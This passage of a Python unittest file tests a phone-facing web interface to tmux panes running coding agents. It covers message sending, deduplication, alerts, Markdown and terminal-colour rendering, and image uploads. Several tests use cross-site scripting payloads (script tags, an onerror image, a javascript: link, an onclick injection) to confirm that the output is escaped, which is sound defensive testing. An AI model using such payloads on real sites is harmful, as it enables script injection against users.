        self.assertEqual(self.ask("s3cret/p/7-9", text="ok", last=last), (409, "Not sent: it has said something new. Look again."))
        self.typed.assert_called_once_with("%7", "ok")
        self.assertEqual(self.ask("s3cret/p/7-9", text="ok")[0], 200)  # what you type yourself is not held back

    def test_a_page_of_an_older_version_is_told_to_load_anew(self):
        self.assertIn(f'data-page="{web.WEB_PAGE}"', self.ask("s3cret/")[1])
        for method, page, code in (("GET", web.WEB_PAGE, 200), ("GET", "older", 302), ("GET", None, 302), ("POST", "older", 200)):  # what it sends still counts
            connection = http.client.HTTPConnection(self.base.split("/")[2], timeout=5)
            connection.request(method, "/s3cret/p/7-9", "text=hi" if method == "POST" else None, {"X-Have": "", **({"X-Page": page} if page else {})})
            self.assertEqual(connection.getresponse().status, code, (method, page))
            connection.close()

    def test_what_is_sent_again_with_the_same_number_is_done_once(self):
        for form in ({"text": "deploy it", "id": "a"}, {"key": "Enter", "id": "b"}):
            self.assertEqual([self.ask("s3cret/p/7-9", **form)[0] for _ in range(3)], [200, 200, 200])
        self.typed.assert_called_once_with("%7", "deploy it")
        self.assertEqual(self.keys.count("Enter"), 1)
        self.ask("s3cret/p/7-9", text="deploy it", id="c")
        self.typed.return_value = False
        self.assertEqual([self.ask("s3cret/p/7-9", text="x", id="d")[0] for _ in range(2)], [409, 409])  # what was refused may be tried again
        self.assertEqual(self.typed.call_count, 4)

    def test_what_the_phone_gave_up_on_is_not_worked_out(self):
        # On a Mac at its limits every try took longer than the phone waits: they piled up until the server had too many files open
        given_up, go_on, asked, at_once, most = 6, threading.Event(), [], [0], [0]

        def rows(only):
            asked.append(only or "")
            at_once[0] += 1
            most[0] = max(most[0], at_once[0])
            go_on.wait(10)
            at_once[0] -= 1
            return [self.row]
        def until(true):
            end = time.time() + 5
            while not true() and time.time() < end:
                time.sleep(0.01)
        self.rows = rows
        tries = [socket.create_connection(("127.0.0.1", int(self.base.split(":")[-1].strip("/")))) for _ in range(1 + given_up)]
        for i, phone in enumerate(tries):
            phone.sendall(b"GET /s3cret/ HTTP/1.1\r\nHost: x\r\n\r\n")
            until(lambda: asked)  # the first is being worked out when the others come
            if i:
                phone.close()
        with ThreadPoolExecutor(2) as waiting:
            pane, last = waiting.submit(self.ask, "s3cret/p/7-9"), waiting.submit(self.ask, "s3cret/")
            until(lambda: "%7" in asked)  # a pane does not wait for the list
            time.sleep(0.2)
            go_on.set()
            self.assertEqual((pane.result(5)[0], last.result(5)[0]), (200, 200))
        self.assertIn(b"200 OK", tries[0].recv(100))
        tries[0].close()
        self.assertEqual((sorted(asked), most[0]), (["", "", "%7"], 2))

    def test_what_a_proxy_says_is_not_taken_for_the_mac(self):
        for path in ("s3cret/p/8-9", "wrong/"):
            with self.assertRaises(urllib.error.HTTPError) as refused:
                self.view(path)
            refused.exception.close()
            self.assertIn("X-Tag", refused.exception.headers)

    def test_reading_a_reply_answers_its_alert_but_loading_it_does_not(self):
        self.assertIn(" data-bell>", self.ask("s3cret/p/7-9")[1])
        self.cleared.assert_not_called()  # it may have been loaded ahead of a tap
        self.ask("s3cret/p/7-9", seen="1")
        self.cleared.assert_called_once_with("%7")
        self.assertEqual(self.keys, [])
        for needs, held, bell in (("", "1", True), ("", "", False)):  # an alert the desktop holds back is unread all the same
            self.row["pane"].pane_needs_input, self.row["pane"].pane_alert_held = needs, held
            self.assertEqual(" data-bell>" in self.ask("s3cret/p/7-9")[1], bell)

    def test_what_an_agent_wrote_never_becomes_markup(self):
        self.screen = "─" * 30 + "\n<i>sure?</i>\n❯ 1. \"><script>\n  2. <img src=x>\n\nesc to cancel"
        page = self.ask("s3cret/p/7-9?screen=1")[1]
        self.assertIn("&lt;script&gt;alert(1)&lt;/script&gt; <b>bold</b>", page)
        self.assertIn('<p class="ask">&lt;i&gt;sure?&lt;/i&gt;</p><button data-pick="1" data-name="&quot;&gt;&lt;script&gt;"><i>1</i>&quot;&gt;&lt;script&gt;</button>', page)
        self.assertEqual(page.count("2. &lt;img src=x&gt;"), 1)
        self.said = "👤 YOU\n" + ">" * 3000 + " deep\n\n🤖 AGENT\n**fine**"  # what cannot be laid out does not take the rest with it
        self.assertIn("<b>fine</b>", self.ask("s3cret/p/7-9")[1])
        self.assertEqual((len(re.findall(r"<script", page)), len(re.findall(r"<i>\D|<img", page))), (1, 0))

    def test_a_page_holds_the_latest_messages_and_reaches_back_to_the_first(self):
        self.said = "".join(f"👤 YOU\nask {i}\n\n🤖 AGENT\nreply {i}\n\n" for i in range(50))  # 100 messages, two each

        def shown(query=""):
            page = self.ask("s3cret/p/7-9" + query)[1]
            return re.search(r'data-from="(\d+)" data-total="(\d+)"', page).groups(), re.findall(r">((?:ask|reply) \d+)<", page)
        at, said = shown()
        self.assertEqual((at, said[0], said[-1], len(said)), (("80", "100"), "ask 40", "reply 49", 20))
        at, said = shown("?from=50")
        self.assertEqual((at, said[0], said[-1], len(said)), (("50", "100"), "ask 25", "reply 49", 50))
        self.assertEqual(shown("?from=0")[1][0], "ask 0")
        self.assertEqual(shown("?from=100"), shown())  # the pane moved on to a shorter conversation

    def test_a_proxy_in_between_neither_keeps_nor_rewrites_a_page(self):
        with urllib.request.urlopen(self.base + "s3cret/p/7-9", timeout=5) as r:
            self.assertEqual(r.headers["Cache-Control"], "no-store, no-transform")

    def test_text_is_typed_and_a_refusal_is_reported(self):
        code, page = self.ask("s3cret/p/7-9", text="你好\r\nthere")
        self.typed.assert_called_once_with("%7", "你好\nthere")
        self.assertEqual((code, self.keys), (200, ["leaves copy mode"]))  # there, Enter would not reach the agent
        self.assertIn('waits" id="w0"><p>你好<br>there</p>', page)  # until the dialogue has it
        self.said += "\n\n👤 YOU\n你好\nthere"
        self.assertNotIn(b"waits", self.view("s3cret/p/7-9")[2])
        self.typed.return_value = False
        self.assertEqual(self.ask("s3cret/p/7-9", text="hi")[0], 409)
        self.assertEqual(self.ask("s3cret/p/7-9", key="C-c")[0], 409)
        self.typed.reset_mock()
        for agent, command in (("", "zsh"), ("", "vim"), ("claude", "zsh")):  # the last: suspended with Ctrl-Z, the shell reads the keys
            self.row.update(agent=agent, pane=PaneContext("my proj:1.2", "1", command, "t", tmux_id="%7", server="9"))
            for form in ({"text": "hi"}, {"key": "Enter"}, {"pick": "1", "name": "Yes"}, {"walk": "1"}, {"aside": "1"}):
                self.assertEqual(self.ask("s3cret/p/7-9", **form), (409, "Not sent: no agent is running in this pane."))
            self.assertNotIn("data-types", self.ask("s3cret/p/7-9")[1])
        self.typed.assert_not_called()
        self.assertEqual(set(self.keys), {"leaves copy mode"})

    def test_a_picture_is_kept_for_the_message_that_names_it(self):
        jpeg = b"\xff\xd8\xff\xe0 a picture"

        def post(path, data, size=0):
            with socket.create_connection(("127.0.0.1", int(self.base.split(":")[-1].strip("/"))), timeout=5) as phone:
                phone.sendall(f"POST /{path} HTTP/1.0\r\nContent-Length: {size or len(data)}\r\n\r\n".encode() + data)
                phone.shutdown(socket.SHUT_WR)
                head, _, body = phone.makefile("rb").read().partition(b"\r\n\r\n")
            return int(head.split()[1]), body.decode()
        code, path = post("s3cret/", jpeg)
        self.addCleanup(os.unlink, path)
        self.assertTrue(code == 200 and web.WEB_PICTURE.fullmatch(path), path)
        with open(path, "rb") as f:
            self.assertEqual((f.read(), os.stat(path).st_mode & 0o777), (jpeg, 0o600))  # everyone on this machine can look into /tmp
        for where, data, size, refused in (("wrong/", jpeg, 0, 404), ("s3cret/", b"<html>", 0, 400), ("s3cret/", jpeg, 999, 400), ("s3cret/", jpeg, 5_000_000, 404)):
            self.assertEqual(post(where, data, size)[0], refused, (where, size))  # the last but one: cut off on its way
        self.assertIn('waits" id="w0"><p>[Image] 看这个</p>', self.ask("s3cret/p/7-9", text=f"{path}\n看这个")[1])
        self.typed.assert_called_once_with("%7", f"{path}\n看这个")
        self.said += "\n\n👤 YOU\n[Image #3] 看这个"  # as Claude logs it
        self.assertNotIn(b"waits", self.view("s3cret/p/7-9")[2])

    def test_nothing_is_typed_where_the_agent_has_no_room_for_its_box(self):  # each try left the text in there once more, unseen
        for agent, height, code in (("claude", "5", 409), ("claude", "6", 200), ("agy", "4", 409), ("agy", "5", 200), ("opencode", "3", 200)):
            self.typed.reset_mock()
            self.row.update(agent=agent, pane=PaneContext("my proj:1.2", "1", agent, "t", tmux_id="%7", server="9", height=height))
            self.assertEqual(self.ask("s3cret/p/7-9", text="hi")[0], code, (agent, height))
            self.assertEqual(self.typed.called, code == 200, (agent, height))


class TestMarkdown(unittest.TestCase):
    def test_the_layouts_agents_use(self):
        for text, expected in (
                ("## A `b`\nx **y** *z*\nnext", "<h3>A <code>b</code></h3><p>x <b>y</b> <i>z</i><br>next</p>"),
                ("1. one\n   ```sh\n   echo **hi**\n   ```\n   - two", '<p class="li" style="margin-left:0.0em"><span>1.</span>one</p>'
                 '<pre>echo **hi**</pre><p class="li" style="margin-left:1.2em"><span>•</span>two</p>'),
                ("| a | b |\n|---|:-:|\n| 1<br>2 | `x` |", '<div class="table"><table><tr><th>a</th><th>b</th></tr>'
                 "<tr><td>1<br>2</td><td><code>x</code></td></tr></table></div>"),
                ("> [!tip] Do\n> - this\n\n---", '<blockquote><p><b>Tip</b> Do</p><p class="li" style="margin-left:0.0em"><span>•</span>this</p>'
                 "</blockquote><hr>"),
                ("```\nnever closed", "<pre>never closed</pre>"), ("```\na\n``` and more", "<pre>a</pre><p>and more</p>")):
            self.assertEqual(web.web_markdown(text), expected, text)

    def test_only_web_addresses_become_links(self):
        link = '<a href="https://a.b/c_d_e?x=1&amp;y=2" target="_blank" rel="noopener">'
        self.assertEqual(web.web_inline("[**doc**](https://a.b/c_d_e?x=1&y=2)"), f"{link}<b>doc</b></a>")
        self.assertEqual(web.web_inline("见https://a.b/c_d_e?x=1&y=2。"), f"见{link}https://a.b/c_d_e?x=1&amp;y=2</a>。")
        self.assertEqual(web.web_inline("[f.py:3](src/f.py#L3) [n](file:///a/b%20(c).md)"), "f.py:3 n")
        for text in ("[x](javascript:alert(1))", '[x](https://a.b/"onclick="alert(1))', "`<script>`", "<img src=x onerror=alert(1)>", "\0000\0"):
            page = web.web_markdown(text)
            self.assertNotRegex(page, r'<(?!/?(?:p|code|a)\b)|href="(?!https?://)|"onclick', text)


class TestScreen(unittest.TestCase):
    def test_a_program_that_fills_the_screen_shows_whole_and_in_colour(self):
        # its gauge was an empty box, half of it was off the phone's edge, and a sideways scroll started over with every update
        row = {"pane": PaneContext("m:2.5", "1", "mactop", "t", width="30", alternate_on="1"), "title": "t", "status": "💤 idle", "age": "LIVE", "harness": "📊 Mactop", "agent": ""}
        page = web.web_pane(row, "╭────────╮\n│ \x1b[42m 53% \x1b[49m  │", -1, [], {}, "")
        self.assertIn('<pre class="fit" style="--columns:30">╭────────╮\n│ <span style="background:#9ece6a"> 53% </span>  │</pre>', page)
        self.assertIn("<small>LIVE · 📊 Mactop · 2.5</small>", page)  # neither idle, nor with a button for the terminal that it shows anyway
        self.assertNotIn('id="eye"', page)
        row.update(pane=PaneContext("m:0.1", "1", "zsh", "t"), age=" - ", harness="💻 Shell")
        self.assertIn('<pre>👤 YOU\n<span style="color:#f7768e">x</span></pre>', web.web_pane(row, "👤 YOU\n\x1b[31mx", -1, [], {}, ""))  # no dialogue, whatever it prints

    def test_colours_as_the_terminal_shows_them(self):
        for text, expected in (
                ("a\x1b[1;31mb\x1b[0mc", 'a<span style="font-weight:600;color:#f7768e">b</span>c'), ("\x1b[97;104mx\x1b[39;49my", '<span style="color:#ffffff;background:#8db0ff">x</span>y'),
                ("\x1b[48;2;166;218;149m\x1b[30m 5\x1b[m", '<span style="background:rgb(166 218 149);color:#414868"> 5</span>'), ("\x1b[38;5;208mo", '<span style="color:rgb(255 135 0)">o</span>'),
                ("\x1b[7mX", '<span style="color:#0e0e15;background:#e2e8f0">X</span>'), ("\x1b[32;7mX", '<span style="color:#0e0e15;background:#9ece6a">X</span>'),
                ("\x1b[4:3;58;2;1;2;3mu", '<span style="text-decoration:underline;text-decoration-color:rgb(1 2 3)">u</span>'),
                ("\x0e<i>\x1b[0m\x1b]8;;http://x\x1b\\<b>\x1b]8;;\x1b\\", "&lt;i&gt;&lt;b&gt;")):
            self.assertEqual(web.web_screen(text), f"<pre>{expected}</pre>")


class TestSecretAndRows(unittest.TestCase):
    def test_the_secret_is_private_and_stays(self):
        with tempfile.TemporaryDirectory() as d, patch.object(web, "WEB_SECRET_FILE", os.path.join(d, "a", "secret")):
            first = web.web_secret()
            self.assertEqual(os.stat(web.WEB_SECRET_FILE).st_mode & 0o777, 0o600)
            self.assertGreaterEqual(len(first), 24)
            self.assertEqual(web.web_secret(), first)

    def test_no_other_command_loads_what_only_the_page_needs(self):  # each start of the popup, a preview, a hook took 20 ms longer
        loaded = subprocess.run([sys.executable, "-c", "import sys, tmux_agent_switcher.cli; print(*sys.modules)"], capture_output=True, text=True, check=True,
                                env={**os.environ, "PYTHONPATH": os.path.dirname(os.path.dirname(cli.__file__))}).stdout.split()
        self.assertEqual({"http.server", "hmac", "secrets", "socket", "tmux_agent_switcher.web"} & set(loaded), {"tmux_agent_switcher.web"})

    def test_reading_the_rows_clears_no_alert(self):  # the phone polls them: only the switcher may take an alert as seen
        adapter = MagicMock()
        adapter.name = "claude"
        adapter.get_status.return_value = ("🟠 Claude", "", 1, 1000.0, "t", True)
        with patch.object(cli, "list_all_panes", return_value=[PaneContext("m:1.1", "1", "claude", "t", pane_needs_input="1")]), \
             patch.object(cli, "ProcessTree"), patch.object(cli, "index_shared_state", return_value={"now": 1001.0}), \
             patch.object(cli, "resolve_adapter", return_value=adapter), patch.object(cli, "handle_clear") as clear:
            self.assertTrue(cli.pane_rows()[0]["stale_alert"])
            clear.assert_not_called()

    def test_a_question_that_refuses_itself_does_not_need_you(self):
        adapter, screens = MagicMock(), {"%1": SOON, "%2": held(SOON), "%3": PERMISSION, "%4": held(PERMISSION)}
        adapter.name = "claude"
        adapter.get_status.return_value = ("🟠 Claude", "", 0, 1000.0, "t", False)
        with patch.object(cli, "list_all_panes", return_value=[PaneContext(f"m:1.{i[1]}", "1", "claude", "t", tmux_id=i) for i in screens]), \
             patch.object(cli, "ProcessTree"), patch.object(cli, "index_shared_state", return_value={"now": 1001.0}), \
             patch.object(cli, "resolve_adapter", return_value=adapter), patch.object(cli, "tmux_text", lambda *args: screens[args[-1]]):
            self.assertEqual({r["pane"].tmux_id: r["status"] for r in cli.pane_rows()}, {"%1": "⚡ run", "%2": "⚡ run", "%3": "🔔 input", "%4": "🔔 input"})


if __name__ == "__main__":
    unittest.main()
